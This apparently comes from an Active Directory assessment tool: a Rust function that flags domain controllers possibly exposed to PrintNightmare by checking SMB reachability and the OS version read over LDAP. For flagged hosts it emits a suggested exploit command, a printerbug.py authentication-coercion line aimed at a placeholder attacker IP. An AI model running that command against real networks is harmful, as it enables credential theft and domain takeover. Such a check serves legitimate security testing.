use super::*;

/// PrintNightmare (CVE-2021-1675 / CVE-2021-34527): Print Spooler RPC.
/// We check if SMB is reachable (spooler uses DCERPC over SMB pipe \\spool).
/// Full check requires MS-RPRN enumeration - here we note the attack surface.
pub(super) async fn check_printnightmare(ctx: &mut CveCheckContext<'_>) -> CveFinding {
    // Check if SMB is reachable (necessary for spooler exploitation)
    let smb_open = tokio::time::timeout(
        Duration::from_secs(3),
        TcpStream::connect(format!("{}:{}", ctx.dc, ctx.smb_port)),
    )
    .await
    .map(|r| r.is_ok())
    .unwrap_or(false);

    // Check for DC OS version < Windows Server 2022
    let dc_os = ctx
        .ldap
        .search(
            "(&(objectClass=computer)(userAccountControl:1.2.840.113556.1.4.803:=532480))",
            vec!["operatingSystem"],
        )
        .await
        .ok()
        .and_then(|entries| entries.into_iter().next())
        .and_then(|e| attr_first(&e, "operatingSystem"))
        .unwrap_or_default()
        .to_lowercase();

    let old_os = dc_os.contains("2016") || dc_os.contains("2012") || dc_os.contains("2019");
    let vuln = smb_open && old_os;

    CveFinding {
        cve: "CVE-2021-1675/34527",
        name: "PrintNightmare (Print Spooler)",
        severity: "CRITICAL",
        potentially_vulnerable: vuln,
        note: if vuln {
            "SMB reachable + pre-2022 DC - Print Spooler may allow SYSTEM RCE / domain escalation"
                .into()
        } else if !smb_open {
            "SMB not reachable - cannot exploit".into()
        } else {
            "DC OS appears patched or is Windows Server 2022".into()
        },
        exploit_cmd: if vuln {
            Some(format!(
                "# Coerce auth:\nprinterbug.py {domain}/user:pass {dc} <ATTACKER_IP>\n\
             # Or direct RCE with Rubeus / SharpPrintNightmare",
                domain = ctx.domain,
                dc = ctx.dc
            ))
        } else {
            None
        },
        confidence: "POSSIBLE",
    }
}
